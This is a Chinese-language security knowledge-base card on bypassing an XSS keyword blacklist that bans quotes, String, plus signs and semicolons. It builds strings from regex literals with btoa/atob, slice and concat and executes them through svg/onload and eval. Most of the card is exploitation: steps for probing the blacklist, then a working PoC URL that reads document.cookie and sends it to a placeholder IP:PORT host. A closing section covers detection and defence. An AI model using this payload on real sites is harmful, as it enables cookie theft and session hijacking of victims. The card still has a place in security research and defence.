---
id: web-generic-xss-regex-literal-string-bypass-btoa-concat
title: XSS 黑名单禁引号/String/加号：正则字面量 /.../ 当字符串源，btoa/atob+slice+concat 拼任意串，svg/onload=eval 执行
type: scenario
domain: web
path: web/generic/xss
technique: xss-regex-literal-btoa-slice-concat-string-construction
tags:
- xss
- bypass
- blacklist
- regexp
- btoa
- atob
- no-quotes
- no-plus
- svg-onload
- eval
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1362
  verified_at: '2026-12-18T14:36:22+08:00'
  notes: 已对照原文全文及全部6张图片核对：图01/02 搜索页源码回显 div#rewin_lucenu_keyword 与 </div><div> 闭合；图03 提交 </div><script>alert(1)</script> 无响应包；图04/05 控制台 /XSS/.toString()、btoa(/XSS/)->L1hTUy8=、atob 还原；图06 网络面板 top.jsp/footer.jsp/lucene.jsp 的 svg/onload 请求 200 后出现 JSESSIONID 的 document 请求；PoC 与黑名单枚举与原文一致；已修正卡片把 img 列入逐词黑名单的表述（原文黑名单为 window/cookie/script/alert/document/confirm/string/fromcharcode/onerror/引号/加号/分号）。原文为某证券网站渗透记录（原文已打码），卡片无真实单位名/域名/作者名；dedup 首位 tagged-template 卡 related 0.8905 为标签模板绕过，非同手法；原文未写受影响版本，无 CVE。
url: /docs/web/generic/xss/web-generic-xss-regex-literal-string-bypass-btoa-concat/
draft: false
kb_aliases:
- 正则对象绕过引号黑名单
- /XSS/ toString 字符串
- btoa 正则构造字符串
- atob(btoa(...)).slice concat
- 无引号无加号拼接 XSS
- svg onload eval 单函数
---

## 一句话结论

当 XSS 黑名单同时过滤单双引号、`String`、`+`、`;` 等，写不出字符串字面量也拼不了串时，可拿 JS 正则字面量 `/docum/` 当“字符串源”：`btoa(/docum/)` 把 RegExp 的 toString 值 `"/docum/"` 编码，`atob(btoa(/docum/)).slice(1,-1)` 去掉首尾斜杠得到 `docum`，再用未过滤的 `concat` 拼接成任意字符串，交给未过滤的 `eval`；执行点用 `<svg/onload=...>`（onload 后只写一个赋值/调用表达式，避免空格/`&&` 导致 svg 不渲染）。

## 原理

- 字符串黑名单（引号、`String`）禁掉字面量和 `String.fromCharCode` 后，需要别的可转成字符串的对象：RegExp 字面量 `/XSS/` 的 `toString()` 是 `"/XSS/"`，`btoa()` 会隐式 toString 把 `"/XSS/"` 做 base64，`atob(btoa(/XSS/))` 还原成 `"/XSS/"` 字符串。
- `slice(1,-1)` 去掉首尾斜杠得到 `XSS`；`slice(1)` 去掉前导斜杠得到 `XSS/`。黑名单过滤 `+` 时改用 `str.concat(...)` 连接；`slice`、`concat` 未在黑名单。
- 拼接示例：`atob(btoa(/http:/)).slice(1).concat(/ip:port/)` → `http:/` + `/ip:port/` = `http://ip:port/`（第二个正则自带前导斜杠，正好凑成 `//`）。
- `eval(x)` 求值拼好的 `document.cookie` 字符串即可读出 cookie；`onload=location.href=...` 这类单赋值表达式不需要引号和分号即可执行；多个语句需要分号/空格而它们被禁，所以用 `eval(...)` 在内部执行多段代码。
- 黑名单里 `script`、`alert`、`document`、`cookie`、`window`、`confirm`、`string`、`fromCharCode`、`onerror`、单双引号、`+`、`;` 等逐词命中（大小写无关）直接不返回响应——攻击者据此逐一探测出黑名单再绕；`img` 元素本身受 onerror 等属性黑名单或间接限制。

## 触发条件

- 反射/存储型 XSS，输入回显在 HTML 文本区（可闭合标签），可在 `div` 内闭合出标签。
- 防护是自定义字符串黑名单（大小写无关），存在可用但未列入黑名单的语句执行载体（如 `<svg onload>` 的 onload 属性）与 JS 内建函数（eval/btoa/atob/slice/concat）。
- 事件属性值可不加引号（`<svg/onload=...>` 用 `/` 分隔标签与属性、属性值无引号直至 `>`）。

## 利用步骤

1. 回显确认：搜任意串在源码中看到 `<div ...>搜索关键字: <输入></div>`，输入 `</div>` 闭合成功。
2. 逐词探测黑名单：`</div><script>alert(1)</script><div>` 被拦（无响应）→ 逐一确认 `script/alert/document/string/fromCharCode/onerror/引号/加号/分号` 等；`<img/onerror=...>` 被拦。
3. 换执行载体：`<svg/onload=...>`，属性值不加引号，onload 后只接一个单表达式（无引号、无分号、无空格）。
4. 用正则字面量 + `btoa/atob + slice + concat` 构造 `location.href=...` 和 `eval('document.cookie')`。
5. 发送 PoC URL，观察受害者浏览器跳转/外带 cookie。

## PoC

```text
?keyword=%3Csvg/onload=location.href=atob(btoa(/http:/)).slice(1).concat(/IP:PORT/).concat(eval(atob(btoa(/docum/)).slice(1,-1).concat(atob(btoa(/ent.cookie/)).slice(1,-1))))%3E
```

解码后：

```html
<svg/onload=location.href=atob(btoa(/http:/)).slice(1).concat(/IP:PORT/).concat(eval(atob(btoa(/docum/)).slice(1,-1).concat(atob(btoa(/ent.cookie/)).slice(1,-1))))>
```

拆解：

```js
atob(btoa(/http:/)).slice(1)                 // "http:/"
  .concat(/IP:PORT/)                          // "http:/" + "/IP:PORT/" = "http://IP:PORT/"
  .concat(eval(                               // eval("document.cookie") -> cookie 值
    atob(btoa(/docum/)).slice(1,-1).concat(atob(btoa(/ent.cookie/)).slice(1,-1))
  ))                                          // "docum" + "ent.cookie"
```

## 变体与关联

- 同思路的无引号/关键字构造：[[web-generic-xss-runtime-function-name-construction-vectors]]（属性名当变量、.constructor 取 Function）、[[web-generic-xss-quote-filter-backtick-unquoted-attr]]（反引号/无引号属性值）、[[web-generic-xss-parenthesis-filter-throw-onerror-eval]]。
- 其它黑名单绕过：[[web-generic-xss-filter-bypass-encoding-obfuscation]]。
- 变体：字符串源可换成 `location`/`name`/`document.URL` 等自带字符串属性；拼接可换数组 `join`；base64 可换 `escape`/`unescape`；`eval` 被拦时可试 `setTimeout`/`Function`（若 `constructor` 可用）。
- 限制：若过滤是 HTML 解析器级清洗/sanitizer 或输出做了 HTML 实体编码，本绕过失效。

## 检测与防御

- 检测：请求中出现 `<svg` + `onload` + `btoa(`/`atob(`/`.slice(`/`.concat(` + 正则字面量（`/`…`/`）的组合；WAF 可按这些函数名与 `svg/onload` 组合拦截。
- 防御：不要依赖黑名单（按黑名单可穷举绕过）；回显处按 HTML 上下文做实体编码（`<`→`&lt;` 等）即可彻底阻断；使用成熟 HTML sanitizer + CSP（禁 inline script）。
